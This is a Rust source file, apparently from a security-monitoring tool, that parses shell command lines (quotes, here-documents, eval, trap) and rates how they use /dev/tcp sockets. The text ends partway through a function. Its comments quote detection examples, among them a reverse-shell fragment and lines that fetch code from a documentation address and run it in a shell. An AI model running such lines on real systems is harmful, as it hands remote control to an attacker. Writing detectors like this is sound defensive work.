//! A line that a shell was given: its commands, with its quotes, and what it
//! does with the network.

use super::extended::code::{self, Given};
use super::extended::commands::{assigns, base, Cmd};
use super::extended::secrets::names::reads_text;
use super::procs::{is_shell, norm_name};
use super::shells;
use std::collections::HashSet;
use std::ops::Range;
use tripvex_common::ProcInfo;

/// A word without its quotes.
#[derive(Default, Clone, Debug)]
pub(super) struct Word {
    pub(super) text: String,
    /// The shell still puts something else in its place.
    pub(super) open: bool,
    /// A backslash stands in the middle of it.
    pub(super) slash: bool,
    /// It is a redirection, or begins with one.
    redirects: bool,
    /// It is `<<`: lines follow that are its input.
    document: bool,
    /// Some of it stands in quotes.
    quotes: bool,
    any: bool,
}

#[derive(Default, Clone, Debug)]
pub(super) struct Simple {
    /// As in `Cmd`; ")" after a group.
    pub(super) after: &'static str,
    pub(super) words: Vec<Word>,
    pub(super) left: bool,
    /// A `)` ends the shell that it ran in.
    last: bool,
    /// What it prints is the next command: `$(cat x)`, and not `a=$(cat x)`.
    runs: bool,
    /// What stands in quotes in it: where, in characters of the line, and in
    /// which of its words.
    quoted: Vec<(Range<usize>, usize)>,
    /// Its here document, unless a shell reads it: then those are commands.
    here: String,
}

pub(super) const MOST_COMMANDS: usize = 32;
/// So many lines within a line.
const DEEP: u32 = 4;

/// The commands of a line that a shell was given.
pub(super) fn split(line: &str) -> Vec<Simple> {
    let mut out = commands(line, MOST_COMMANDS);
    out.truncate(MOST_COMMANDS + 1);
    out
}

fn commands(line: &str, most: usize) -> Vec<Simple> {
    commands_in(line, most, DEEP)
}

fn commands_in(line: &str, most: usize, deep: u32) -> Vec<Simple> {
    let mut out = Vec::new();
    for s in parts(line, most) {
        let words: Vec<&str> = s.words.iter().map(|w| w.text.as_str()).collect();
        let rest = own_line(&words).map_or(String::new(), |r| words[r].join(" "));
        // (`eval "$a"`: what that runs stands elsewhere.)
        let variable = rest
            .strip_prefix('$')
            .is_some_and(|r| r.chars().all(|c| c.is_alphanumeric() || "_{}".contains(c)));
        match deep > 0 && !(variable || matches!(rest.as_str(), "" | "-")) {
            true => out.extend(commands_in(&rest, most, deep - 1)),
            false => out.push(s),
        }
    }
    out
}

/// The words that are a line for the shell itself: `eval 'id; uname'`,
/// `trap 'id; uname' EXIT`, also behind `then`.
fn own_line(words: &[&str]) -> Option<Range<usize>> {
    const AHEAD: [&str; 10] = [
        "then", "do", "else", "elif", "if", "while", "until", "!", "command", "builtin",
    ];
    let ahead = |w: &&&str| AHEAD.contains(&w.trim_start_matches('\\'));
    let at = words.iter().take_while(ahead).count();
    match *words.get(at)? {
        "eval" => Some(at + 1..words.len()),
        "trap" if words.len() > at + 2 => Some(at + 1..at + 2),
        _ => None,
    }
}

fn parts(line: &str, most: usize) -> Vec<Simple> {
    let mut out = pieces(line, most, DEEP);
    out.iter_mut().for_each(Simple::without_brackets);
    out.retain(|s| !s.words.is_empty());
    out
}

impl Simple {
    /// `{ id; }`
    fn without_brackets(&mut self) {
        let n = self.words.iter().take_while(|w| w.text == "{").count();
        self.words.drain(..n);
        for (_, word) in &mut self.quoted {
            *word = word.saturating_sub(n);
        }
    }
}

/// (`commands_of` does not know quotes: made for configuration files, it would
/// take the `|` in `ffmpeg -i "concat:/tmp/a.ts|/tmp/b.ts"` for a pipe.)
///
/// `deep`: so many here documents within here documents are read.
fn pieces(line: &str, most: usize, deep: u32) -> Vec<Simple> {
    fn end(out: &mut [Simple], w: &mut Word) {
        let w = std::mem::take(w);
        if let Some(s) = out.last_mut().filter(|_| w.any) {
            s.words.push(w);
        }
    }
    let c: Vec<char> = line.chars().take(shells::MAX_COMMAND).collect();
    let mut out = vec![Simple::default()];
    let mut w = Word::default();
    let mut quote: Option<char> = None;
    // Where the text in the quotes begins.
    let mut from = 0;
    // What was open around `$(`, "`" and `(`: inside, quotes begin anew.
    let mut around: Vec<(char, Option<char>)> = Vec::new();
    // The first command of this line of the text, and what is open in it where
    // `<<` is something else: `((1<<2))`, `${x:-<<y}`.
    let (mut first, mut sums, mut braces) = (0, false, 0);
    let mut i = 0;
    while i < c.len() && out.len() <= most {
        let n = c.get(i + 1).copied().unwrap_or(' ');
        let mut sep: Option<(&'static str, usize)> = None;
        let before = quote;
        match (quote, c[i]) {
            (Some(q), x) if x == q => quote = None,
            (Some('\''), x) => w.text.push(x),
            // `$((1+2))` runs nothing.
            (_, '$') if n == '(' && c.get(i + 2) == Some(&'(') => {
                while i < c.len() && !(c[i] == ')' && c.get(i + 1) == Some(&')')) {
                    w.text.push(c[i]);
                    i += 1;
                }
                w.text.push_str("))");
                w.any = true;
                i += 1;
            }
            (_, '$') if n == '(' => {
                around.push(('(', quote.take()));
                sep = Some(("$(", 2));
            }
            (_, '`') => match around.pop() {
                Some(('`', q)) => {
                    quote = q;
                    sep = Some((")", 1));
                }
                other => {
                    around.extend(other);
                    around.push(('`', quote.take()));
                    sep = Some(("`", 1));
                }
            },
            (Some(_), '\\') if matches!(n, '"' | '\\' | '$' | '`') => {
                w.text.push(n);
                i += 1;
            }
            (Some(_), x) => w.text.push(x),
            // `$'it\'s'`
            (None, '$') if n == '\'' => {
                w.text.push('$');
                w.any = true;
                w.quotes = true;
                from = i + 2;
                i = from;
                while i < c.len() && c[i] != '\'' {
                    i += usize::from(c[i] == '\\' && i + 1 < c.len());
                    w.text.push(c[i]);
                    i += 1;
                }
                let at = out.last().map_or(0, |s| s.words.len());
                let quoted = (from..i.min(c.len()), at);
                out.last_mut()
                    .into_iter()
                    .for_each(|s| s.quoted.push(quoted.clone()));
            }
            (None, q @ ('\'' | '"')) => {
                quote = Some(q);
                w.any = true;
                w.quotes = true;
            }
            (None, '\\') => {
                w.quotes = true;
                if n != '\n' {
                    w.slash |= w.any && n.is_ascii_alphanumeric();
                    w.text.push(n);
                    w.any = true;
                }
                i += 1;
            }
            (None, '<' | '>') if n == '(' => {
                around.push(('(', None));
                sep = Some(("<(", 2));
            }
            (None, '(') => {
                sums |= n == '(';
                around.push(('(', None));
                sep = Some((";", 1));
            }
            (None, ')') => {
                sums &= n != ')';
                match around.pop() {
                    Some((_, q)) => quote = q,
                    // `case $f in /srv/*) echo x;; esac`: a pattern.
                    None => {
                        w = Word::default();
                        out.last_mut().into_iter().for_each(|s| s.words.clear());
                    }
                }
                sep = Some((")", 1));
            }
            (None, '&') if n == '&' => sep = Some((";", 2)),
            (None, '|') if n == '|' => sep = Some((";", 2)),
            // `2>&1`, `&>file`
            (None, '&') if n == '>' || w.text.ends_with(['>', '<']) => {
                if !w.text.ends_with(['>', '<']) {
                    end(&mut out, &mut w);
                }
                w.text.push('&');
                w.any = true;
            }
            (None, '&') => sep = Some(("&", 1)),
            (None, '|') => sep = Some(("|", if n == '&' { 2 } else { 1 })),
            (None, ';' | '\n') => sep = Some((";", 1)),
            (None, x) if x.is_whitespace() => end(&mut out, &mut w),
            (None, '#') if !w.any => {
                while i < c.len() && c[i] != '\n' {
                    i += 1;
                }
                continue;
            }
            (None, x @ ('<' | '>')) => {
                // `cat<x` are two words, `2>x` and `{fd}<>x` one.
                let own = match w.redirects {
                    true => w.text.ends_with(['<', '>', '&']),
                    false => {
                        w.text == "&"
                            || w.text.bytes().all(|b| b.is_ascii_digit())
                            || w.text.starts_with('{') && w.text.ends_with('}')
                    }
                };
                if !own {
                    end(&mut out, &mut w);
                }
                w.text.push(x);
                w.any = true;
                w.redirects = true;
                w.document |= x == '<' && n == '<' && !sums && braces == 0;
            }
            (None, x) => {
                match x {
                    '{' if w.text.ends_with('$') => braces += 1,
                    '}' if braces > 0 => braces -= 1,
                    _ => {}
                }
                w.open |= matches!(x, '?' | '*' | '[' | '{' | '$');
                w.text.push(x);
                w.any = true;
            }
        }
        if before.is_some() && quote.is_none() {
            out.last_mut()
                .into_iter()
                .for_each(|s| s.quoted.push((from..i, s.words.len())));
        }
        if let Some((after, len)) = sep {
            // (`"$(curl ...)"`: nothing stands before it in its quotes.)
            let substitutes = matches!(after, "$(" | "`");
            w.any &= !(w.text.is_empty() && substitutes);
            // (`a=$(cat x)`: what it prints is a part of that word.)
            let mut runs = substitutes && !w.any;
            end(&mut out, &mut w);
            if let Some(last) = out.last_mut() {
                last.left = after == "&";
                last.last = after == ")";
                let words = last.words.iter().map(|w| w.text.as_str()).collect();
                runs &= Cmd::of(words).program().is_none();
            }
            if c[i] == '\n' {
                i = here_documents(&c, i, &mut out, first, (most, deep));
                (first, sums, braces) = (out.len(), false, 0);
            }
            out.push(Simple {
                after,
                runs,
                ..Default::default()
            });
            i = c.len().min(i + len);
            from = i;
            continue;
        }
        if before.is_none() && quote.is_some() {
            from = i + 1;
        }
        i += 1;
    }
    end(&mut out, &mut w);
    out
}

/// Reads the here documents of the commands from `first` on, which begin after
/// the line break at `at`. Returns the place of the one that ends them.
fn here_documents(
    c: &[char],
    mut at: usize,
    out: &mut Vec<Simple>,
    first: usize,
    (most, deep): (usize, u32),
) -> usize {
    let all = out.len();
    for j in first.min(all)..all {
        let words = out[j].words.iter().enumerate();
        let begins: Vec<(String, bool)> = words
            .filter(|(_, w)| w.document)
            .filter_map(|(i, w)| {
                let (_, sign, end) = redirection(&w.text)?;
                let next = || out[j].words.get(i + 1);
                let (end, quotes) = match end.trim_start_matches('-') {
                    "" => next().map(|n| (n.text.as_str(), n.quotes))?,
                    end => (end, w.quotes),
                };
                (sign == "<<").then(|| (end.to_string(), quotes))
            })
            .collect();
        for (end, quotes) in begins {
            // (Without its end it is all that follows.)
            let from = c.len().min(at + 1);
            let (mut to, mut next) = (c.len(), c.len());
            let mut line = from;
            while line < c.len() {
                let len = c[line..].iter().position(|x| *x == '\n');
                let stop = len.map_or(c.len(), |n| line + n);
                let text = c[line..stop].iter().skip_while(|x| **x == '\t');
                if text.copied().eq(end.chars()) {
                    (to, next) = (line, stop);
                    break;
                }
                line = stop + 1;
            }
            let body: String = c[from..to].iter().collect();
            let mut pipe = (j..all).take_while(|k| *k == j || out[*k].after == "|");
            let commands = deep > 0 && pipe.any(|k| Part::of(&out[k]).takes_lines());
            let left = most.saturating_sub(out.len());
            let inside = match commands {
                true => pieces(&body, left, deep - 1),
                // `$(id)` in it is run.
                false if !quotes && deep > 0 && body.contains(['$', '`']) => {
                    let text = format!("\"{}\"", body.replace('"', "\\\""));
                    let found = pieces(&text, left, deep - 1).into_iter().skip(1);
                    found.filter(|s| s.after != ")").collect()
                }
                false => Vec::new(),
            };
            if !commands {
                out[j].quoted.push((from..to, usize::MAX));
                out[j].here.push_str(&body);
            }
            out.extend(inside.into_iter().map(|mut s| {
                s.runs &= commands;
                s.after = if s.after.is_empty() { ";" } else { s.after };
                match commands {
                    true => s.quoted.iter_mut().for_each(|(r, _)| {
                        *r = r.start + from..r.end + from;
                    }),
                    false => s.quoted.clear(),
                }
                s
            }));
            at = next;
        }
    }
    at
}

/// A redirection: the descriptor, its sign and what follows in the same word.
fn redirection(w: &str) -> Option<(&str, &str, &str)> {
    let fd = match w.starts_with('{') {
        true => w.find('}')? + 1,
        false => w.find(|c: char| !c.is_ascii_digit())?,
    };
    let (fd, rest) = w.split_at(fd);
    let sign = rest.find(|c| !matches!(c, '<' | '>' | '&'));
    let (sign, to) = rest.split_at(sign.unwrap_or(rest.len()));
    sign.contains(['<', '>']).then_some((fd, sign, to))
}

/// The words without redirections, and what is read through one.
pub(super) fn without_redirections<'a>(words: &[&'a str]) -> (Vec<&'a str>, Vec<&'a str>) {
    let (mut out, mut read) = (Vec::new(), Vec::new());
    let mut it = words.iter().copied();
    while let Some(w) = it.next() {
        let Some((_, sign, file)) = redirection(w) else {
            out.push(w);
            continue;
        };
        let file = Some(file).filter(|f| !f.is_empty()).or_else(|| it.next());
        read.extend(file.filter(|_| sign.starts_with('<')));
    }
    (out, read)
}

/// What stands after `-c` where a line starts another shell.
pub(super) fn inner(words: &[&str]) -> Option<String> {
    let cmd = Cmd::of(words.to_vec());
    let (p, args) = cmd.program()?;
    let shell = is_shell(&norm_name(base(p))) || matches!(base(p), "su" | "runuser");
    let c = |a: &&str| a.starts_with('-') && !a.starts_with("--") && a.ends_with('c');
    let at = args.iter().position(c).filter(|_| shell)?;
    args.get(at + 1).map(|l| l.to_string())
}

/// The same where another program is told to start the shell, as a place in
/// `words`: `docker exec x sh -c LINE`.
fn line_in(words: &[&str]) -> Option<usize> {
    let cmd = Cmd::of(words.to_vec());
    let (p, args) = cmd.program()?;
    let first = words.len() - args.len() - 1;
    let shell = |w: &str| is_shell(&norm_name(base(w))) || matches!(base(w), "su" | "runuser");
    let text = reads_text(&norm_name(base(p)));
    let at = (first..words.len()).find(|i| shell(words[*i]))?;
    let c = |a: &&str| a.starts_with('-') && !a.starts_with("--") && a.contains('c');
    let c = words[at + 1..].iter().position(c).filter(|_| !text)?;
    Some(at + c + 2).filter(|i| *i < words.len())
}

/// The line that a shell was given, where its arguments are known one by one.
/// What follows is for that line, and can be what a visitor typed:
/// `sh -c 'grep -- "$1" /srv/docs' sh TEXT`.
pub(super) fn exact<'a>(args: &[&'a str]) -> Option<&'a str> {
    let Given::Code(_) = code::shell(args) else {
        return None;
    };
    let c = |a: &&str| a.starts_with('-') && !a.starts_with("--") && a.contains('c');
    let after = args.iter().skip(args.iter().position(c)? + 1);
    after.copied().find(|a| !a.starts_with('-'))
}

/// The command line of a process, for the functions here. Of a shell whose
/// arguments were read one by one, only the line.
pub(super) fn of_process(p: &ProcInfo) -> String {
    let read = p.shell.as_deref().filter(|s| !s.argv.is_empty());
    let read = read.filter(|s| is_shell(&norm_name(&s.name)) && is_unix(&norm_name(&p.name)));
    let args: Vec<&str> = read.map_or(Vec::new(), |s| {
        s.argv.iter().skip(1).map(String::as_str).collect()
    });
    match exact(&args) {
        Some(line) => format!("sh -c {}", line),
        None => p.cmdline.clone(),
    }
}

/// A shell that reads such lines. (`bash-static`, `ksh93`)
pub(super) fn is_unix(name: &str) -> bool {
    let like = |s: &&str| {
        let more = name.strip_prefix(*s);
        more.is_some_and(|m| !m.starts_with(char::is_alphabetic))
    };
    ["bash", "ksh", "zsh"].iter().any(like)
        || matches!(name, "rbash" | "mksh" | "lksh" | "yash" | "posh")
        || is_shell(name) && !matches!(name, "cmd" | "powershell" | "pwsh")
}

/// What ssh was told to run on the other side.
pub(super) fn of_ssh(cmdline: &str) -> Option<&str> {
    const VALUED: &str = "BbcDEeFIiJLlmOopQRSWw";
    let mut words = cmdline.split_whitespace().skip(1);
    while let Some(w) = words.next() {
        let Some(options) = w.strip_prefix('-') else {
            let host = w.as_ptr() as usize - cmdline.as_ptr() as usize;
            return Some(&cmdline[host + w.len()..]);
        };
        if options.find(|c| VALUED.contains(c)) == options.len().checked_sub(1) {
            words.next();
        }
    }
    None
}

/// The line in the command line of a shell, which has lost its own quotes:
/// `bash -lc LINE`. `None`: it runs a script, and the rest is for that.
pub(super) fn of_shell(cmdline: &str) -> Option<&str> {
    let (_, rest) = cmdline.trim_start().split_once(' ')?;
    let args: Vec<&str> = rest.split_whitespace().collect();
    let behind = |w: &str| &rest[w.as_ptr() as usize - rest.as_ptr() as usize + w.len()..];
    match code::shell(&args) {
        Given::Code(_) => {
            let c = |a: &&&str| a.starts_with('-') && !a.starts_with("--") && a.contains('c');
            let line = behind(args.iter().find(c)?).trim_start();
            Some(line.strip_prefix("-- ").unwrap_or(line))
        }
        // `bash -i >& /dev/tcp/...`, from a program that knows no redirections
        Given::Script(s) if redirection(s).is_none() && s != "&" => None,
        Given::Nothing => None,
        _ => Some(cmdline),
    }
}

/// The line with `_` for what stands in quotes, except where a shell is given
/// it: `echo 'x | sh' | wc -c` runs no second shell. Of such a line in the
/// line, again only what it runs. The name of a program loses its quotes:
/// `'curl' x`.
pub(super) fn without_text(line: &str) -> String {
    only_commands(line, DEEP)
}

fn only_commands(line: &str, deep: u32) -> String {
    enum Put {
        /// `_`
        Nothing,
        /// What stands there, without the quotes around it.
        Plain,
        Line(String),
    }
    let mut all = pieces(line, usize::MAX, DEEP);
    all.iter_mut().for_each(Simple::without_brackets);
    let parts: Vec<Part> = all.iter().map(Part::of).collect();
    let for_a_shell = for_a_shell(&parts);
    let c: Vec<char> = line.chars().collect();
    let mut put: Vec<(Range<usize>, Put)> = Vec::new();
    for (i, s) in all.iter().enumerate().filter(|(_, s)| !s.quoted.is_empty()) {
        let words: Vec<&str> = s.words.iter().map(|w| w.text.as_str()).collect();
        // The words that are lines for a shell, and those lines.
        let mut lines: Vec<(Range<usize>, String)> = Vec::new();
        let next = parts[i + 1..].iter().take_while(|c| c.after == "|");
        let says = parts[i].says();
        if let Some(says) = says.filter(|_| next.into_iter().any(Part::takes_lines)) {
            lines.push((0..words.len(), says));
        } else if let Some(r) = own_line(&words) {
            lines.push((r.clone(), words[r].join(" ")));
        } else if let Some(at) = line_in(&words) {
            lines.push((at..at + 1, words[at].to_string()));
        }
        for (at, w) in words.iter().enumerate() {
            if let Some(rest) = w.strip_prefix("<<<").filter(|_| parts[i].takes_lines()) {
                let next = words.get(at + 1).filter(|_| rest.is_empty());
                let text = next.map_or(rest, |w| w);
                lines.push((at..at + 1 + usize::from(next.is_some()), text.into()));
            }
            if let Some((_, text)) = kept(w).filter(|(n, _)| for_a_shell.contains(n)) {
                lines.push((at..at + 1, text.into()));
            }
        }
        let program = Cmd::of(words.clone());
        let program = program.program().map(|(_, a)| words.len() - a.len() - 1);
        let mut begun: Vec<usize> = Vec::new();
        for (r, word) in &s.quoted {
            let Some(l) = lines.iter().position(|(words, _)| words.contains(word)) else {
                let sign = |c: &char| c.is_alphanumeric() || "_./-${}".contains(*c);
                let around = (r.start.checked_sub(1).map(|i| c[i]), c.get(r.end).copied());
                let quotes = around.0 == around.1 && matches!(around.0, Some('"' | '\''));
                let plain = program == Some(*word) && quotes && r.start < r.end;
                put.push(match plain && c[r.clone()].iter().all(sign) {
                    true => (r.start - 1..r.end + 1, Put::Plain),
                    false => (r.clone(), Put::Nothing),
                });
                continue;
            };
            if deep == 0 {
                continue;
            }
            if begun.contains(&l) {
                put.push((r.clone(), Put::Line(String::new())));
                continue;
            }
            begun.push(l);
            let text = only_commands(&lines[l].1, deep - 1);
            // (As it stands there, where nothing is hidden in it.)
            if !text.chars().eq(c[r.clone()].iter().copied()) {
                put.push((r.clone(), Put::Line(text)));
            }
        }
    }
    put.sort_by_key(|(r, _)| r.start);
    let mut out = String::with_capacity(line.len());
    let mut at = 0;
    for (r, put) in put {
        out.extend(&c[at.min(r.start)..r.start]);
        match put {
            Put::Nothing => out.extend(r.clone().map(|_| '_')),
            Put::Plain => out.extend(&c[r.start + 1..r.end - 1]),
            Put::Line(text) if text.is_empty() => {}
            Put::Line(text) => {
                out.push(' ');
                out.push_str(&text);
            }
        }
        at = r.end;
    }
    out.extend(&c[at..]);
    out
}

/// `NAME=TEXT`
fn kept(w: &str) -> Option<(&str, &str)> {
    w.split_once('=').filter(|_| assigns(w))
}

/// The variables whose text a shell runs, or that say where it reads:
/// `a='...'; eval "$a"`, `a=/dev/tcp/192.0.2.1/443; sh <$a`.
fn for_a_shell<'a>(all: &'a [Part<'a>]) -> HashSet<&'a str> {
    fn names(w: &str) -> impl Iterator<Item = &str> {
        w.split('$').skip(1).map(|w| {
            let w = w.trim_start_matches(['{', '!']);
            let end = w.find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'));
            &w[..end.unwrap_or(w.len())]
        })
    }
    let mut out: HashSet<&str> = HashSet::new();
    // Does a command from there on run what it reads? And one in its pipe?
    let (mut later, mut piped) = (false, false);
    for c in all.iter().rev() {
        let runs = c.runs();
        later |= runs;
        let given = match own_line(&c.words) {
            _ if piped => 0..c.words.len(),
            Some(words) => words,
            None => line_in(&c.words).map_or(0..0, |at| at..at + 1),
        };
        out.extend(c.words[given].iter().flat_map(|w| names(w)));
        out.extend(c.to.iter().filter(|_| later).flat_map(|r| names(r.to)));
        for (name, text) in c.words.iter().filter_map(|w| kept(w)) {
            if out.contains(name) {
                out.extend(names(text));
            }
        }
        piped = c.after == "|" && (runs || piped);
    }
    out
}

/// A program of a line.
pub(super) struct Runs {
    pub(super) name: String,
    pub(super) args: Vec<String>,
    /// What the line gives it to read: `echo TEXT | python3`.
    pub(super) reads: String,
    /// What it prints goes to a shell.
    pub(super) sent_on: bool,
}

/// The programs of a line.
pub(super) fn programs(line: &str) -> Vec<Runs> {
    let all = commands(line, usize::MAX);
    let all: Vec<Part> = all.iter().map(Part::of).collect();
    let mut out = Vec::new();
    for (i, c) in all.iter().enumerate() {
        let cmd = Cmd::of(c.words.clone());
        if let Some((p, args)) = cmd.program() {
            let name = norm_name(base(p));
            let reads = match code::interpreter(&name) {
                true => given_text(&all, i).join("\n"),
                false => String::new(),
            };
            out.push(Runs {
                name,
                args: args.iter().map(|a| a.to_string()).collect(),
                reads,
                sent_on: sent_on(&all[i + 1..]),
            });
        }
    }
    out
}

/// What the line itself gives the shell or interpreter `i` to run: on its
/// standard input, or in a file that it wrote before.
fn given_text(all: &[Part], i: usize) -> Vec<String> {
    let c = &all[i];
    let cmd = Cmd::of(c.words.clone());
    let Some((p, args)) = cmd.program() else {
        return Vec::new();
    };
    let name = norm_name(base(p));
    let script = match is_shell(&name) {
        true => code::script(&name, args),
        false if code::interpreter(&name) => code::script(&name, args),
        false => Some(p).filter(|p| p.contains('/')),
    };
    let mut out: Vec<String> = Vec::new();
    if let Some(f) = script {
        let wrote = |k: &&Part| k.to.iter().any(|r| r.sign.starts_with('>') && r.to == f);
        out.extend(all[..i].iter().filter(wrote).filter_map(Part::says));
        return out;
    }
    let code = matches!(code::given(&name, args), Some((Given::Input, _)));
    if !code && !c.takes_lines() {
        return out;
    }
    let text = c.to.iter().filter(|r| r.sign == "<<<");
    out.extend(text.map(|r| r.to.to_string()));
    out.extend(Some(c.here.to_string()).filter(|h| !h.is_empty()));
    for k in (1..=i).rev().take_while(|k| all[*k].after == "|") {
        out.extend(all[k - 1].says());
    }
    // `python3 <(echo '...')`
    let next = all.get(i + 1).filter(|n| n.after == "<(");
    out.extend(next.and_then(Part::says));
    out
}

// ---------------------------------------------------------------- the network

/// What a line does with the sockets of the shell itself
/// (`/dev/tcp/HOST/PORT`).
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(super) enum Sockets {
    /// Nothing. Or it only sees whether a port answers, or asks a service of
    /// this host something, as images without curl do to see whether they are
    /// well.
    Harmless,
    /// It opens a connection to another machine and leaves it open for what it
    /// runs then. What for is not in the line.
    Opens,
    /// It sends something to another machine, or reads what that sends.
    Talks,
    /// It runs what comes from there. Also from this host: a tunnel may lead
    /// on.
    Runs,
}

/// Is a shell at the end of the pipe? `after`: what stands behind a command.
fn sent_on(after: &[Part]) -> bool {
    after.iter().take_while(|c| c.after == "|").any(Part::runs)
}

const DEVICES: [&str; 2] = ["/dev/tcp/", "/dev/udp/"];

pub(super) fn sockets(line: &str) -> Sockets {
    sockets_in(line, DEEP)
}

fn sockets_in(line: &str, deep: u32) -> Sockets {
    if deep == 0 || !DEVICES.iter().any(|d| line.contains(d)) {
        return Sockets::Harmless;
    }
    let all = commands(line, usize::MAX);
    let all: Vec<Part> = all.iter().map(Part::of).collect();
    let for_a_shell = for_a_shell(&all);
    let mut worst = Sockets::Harmless;
    for (i, c) in all.iter().enumerate() {
        // `bash -c '...'`, `echo '...' | sh`, `sh <<< '...'`
        let line = line_in(&c.words).map(|i| c.words[i].to_string());
        let code = Cmd::of(c.words.clone());
        let code = code
            .program()
            .is_some_and(|(p, _)| code::interpreter(&norm_name(base(p))));
        let given = if code {
            Vec::new()
        } else {
            given_text(&all, i)
        };
        for l in line.into_iter().chain(given) {
            worst = worst.max(sockets_in(&l, deep - 1));
        }
        for r in &c.to {
            if let Some(host) = host(r.to) {
                worst = worst.max(one_socket(&all, i, r, host));
            }
        }
        // `. /dev/tcp/192.0.2.1/443`, `a=/dev/tcp/192.0.2.1/443; sh <$a`
        let named = |w: &str| DEVICES.iter().any(|d| w.starts_with(d));
        if c.words.iter().any(|w| named(w)) && c.runs() {
            worst = Sockets::Runs;
        }
        for (name, text) in c.words.iter().filter_map(|w| kept(w)) {
            if for_a_shell.contains(name) {
                worst = worst.max(match named(text) {
                    true => Sockets::Runs,
                    false => sockets_in(text, deep - 1),
                });
            }
        }
    }
    worst
}

/// `r`: the redirection of the command `i` that opens it.
fn one_socket(all: &[Part], i: usize, r: &Redirection, host: &str) -> Sockets {
    let c = &all[i];
    // What has it: the command, all after `exec 3<>...`, or the group before
    // `} 3<>...`.
    let (has, from) = match () {
        _ if c.ends_group() => (0..i, 0),
        _ if c.is_exec() => (i + 1..all.len(), i + 1),
        _ => (i..i + 1, i - usize::from(c.substituted() && i > 0)),
    };
    let only = has.len() == 1 && has.start == i;
    let harmless = |j: usize| match all[j].ends_group() {
        true => all[from.min(j)..j].iter().all(Part::harmless),
        false => all[j].harmless(),
    };
    let closed = || {
        let close = |c: &Redirection| c.fd == r.fd && c.to == "-";
        all[i..].iter().any(|c| c.last || c.to.iter().any(close))
    };
    if has
        .into_iter()
        .all(|j| !(only || all[j].uses(r)) || harmless(j))
    {
        // (The end of the shell closes it too: `timeout 1 bash -c 'exec
        // 3<>/dev/tcp/db/5432 && echo up'` asks for the port.)
        let more = |c: &Part| !(c.harmless() || c.ends_group());
        let more = all[i + 1..].iter().any(more);
        match c.is_exec() && more && !this_host(host) && !closed() {
            true => Sockets::Opens,
            false => Sockets::Harmless,
        }
    } else if all[from..].iter().any(Part::runs) {
        Sockets::Runs
    } else if this_host(host) {
        Sockets::Harmless
    } else {
        Sockets::Talks
    }
}

/// The host in `/dev/tcp/HOST/PORT`.
fn host(to: &str) -> Option<&str> {
    let rest = DEVICES.iter().find_map(|d| to.strip_prefix(d))?;
    Some(rest.split('/').next().unwrap_or(""))
}

/// (`127.example.org` is a name like others.)
fn this_host(host: &str) -> bool {
    let number = |h: &str| h.parse::<std::net::IpAddr>();
    host.eq_ignore_ascii_case("localhost")
        || number(host).is_ok_and(|ip| ip.is_loopback() || ip.is_unspecified())
}

struct Redirection<'a> {
    fd: &'a str,
    sign: &'a str,
    to: &'a str,
}

/// A command and its redirections apart.
struct Part<'a> {
    after: &'static str,
    last: bool,
    prints_command: bool,
    words: Vec<&'a str>,
    to: Vec<Redirection<'a>>,
    here: &'a str,
}

impl<'a> Part<'a> {
    fn of(s: &'a Simple) -> Part<'a> {
        let (mut words, mut to) = (Vec::new(), Vec::new());
        let mut it = s.words.iter();
        while let Some(w) = it.next() {
            let Some((fd, sign, file)) = redirection(&w.text).filter(|_| w.redirects) else {
                words.push(w.text.as_str());
                continue;
            };
            let next = || it.next().map_or("", |w| w.text.as_str());
            let file = Some(file).filter(|f| !f.is_empty()).unwrap_or_else(next);
            let fd = match fd {
                "" if sign.starts_with('<') => "0",
                "" => "1",
                fd => fd,
            };
            to.push(Redirection { fd, sign, to: file });
        }
        Part {
            after: s.after,
            last: s.last,
            prints_command: s.runs,
            words,
            to,
            here: &s.here,
        }
    }

    fn substituted(&self) -> bool {
        matches!(self.after, "$(" | "`" | "<(")
    }

    fn ends_group(&self) -> bool {
        let end = ["}", "done", "fi", "esac"];
        match self.words.first() {
            Some(w) => end.contains(w),
            None => self.after == ")",
        }
    }

    fn is_exec(&self) -> bool {
        self.words.contains(&"exec") && Cmd::of(self.words.clone()).program().is_none()
    }

    /// Does it use the descriptor that `opened` has opened?
    fn uses(&self, opened: &Redirection) -> bool {
        let fd = opened.fd;
        if matches!(fd, "0" | "1" | "2") {
            return true;
        }
        // (`3>&-` closes it.)
        let same = |to: &str| match fd.starts_with('{') {
            true => to.starts_with('$'),
            false => to.trim_end_matches('-') == fd,
        };
        let path = |w: &str| w.rsplit_once("/fd/").is_some_and(|(_, n)| same(n));
        self.to
            .iter()
            .any(|r| r.sign.ends_with('&') && same(r.to) || path(r.to))
            || self.words.windows(2).any(|w| w[0] == "-u" && same(w[1]))
            || self
                .words
                .iter()
                .any(|w| path(w) || w.strip_prefix("-u").is_some_and(same))
    }

    /// The text that it only says.
    fn says(&self) -> Option<String> {
        let cmd = Cmd::of(self.words.clone());
        let (p, args) = cmd.program()?;
        match base(p) {
            "echo" | "printf" => Some(args.join(" ")),
            "cat" | "tee" if !self.here.is_empty() => Some(self.here.to_string()),
            _ => None,
        }
    }

    /// Is this a shell that runs what it reads?
    fn takes_lines(&self) -> bool {
        let cmd = Cmd::of(self.words.clone());
        let Some((p, args)) = cmd.program() else {
            return matches!(self.words.first(), Some(&"sudo" | &"doas"));
        };
        let shell = |w: &str| is_shell(&norm_name(base(w)));
        if reads_text(&norm_name(base(p))) {
            return false;
        }
        // (`docker exec -i x sh`)
        let args = match shell(p) {
            true => args,
            false => match args.iter().position(|a| shell(a)) {
                Some(i) => &args[i + 1..],
                None => return base(p) == "su",
            },
        };
        code::shell(args) == Given::Input
    }

    /// Is this nothing to send, and nothing to read? To open a socket for it
    /// only shows whether the port answers.
    fn harmless(&self) -> bool {
        let cmd = Cmd::of(self.words.clone());
        let Some((p, args)) = cmd.program() else {
            // `$(</dev/tcp/...)` reads it.
            let reads = self.substituted() && self.to.iter().any(|r| r.sign == "<");
            return !self.prints_command && !reads;
        };
        match base(p) {
            "echo" | "printf" => !args.iter().any(|a| a.contains(['$', '`'])),
            ":" | "true" | "false" | "exit" | "sleep" | "break" | "return" | "test" | "["
            | "[[" => true,
            "cat" => match args {
                [] => self.to.iter().any(|r| (r.fd, r.to) == ("0", "/dev/null")),
                files => files.iter().all(|f| *f == "/dev/null"),
            },
            _ => false,
        }
    }

    /// Does it run what it is sent, or what has been read?
    fn runs(&self) -> bool {
        if self.prints_command || self.words.first() == Some(&"eval") {
            return true;
        }
        let cmd = Cmd::of(self.words.clone());
        let Some((p, args)) = cmd.program() else {
            return false;
        };
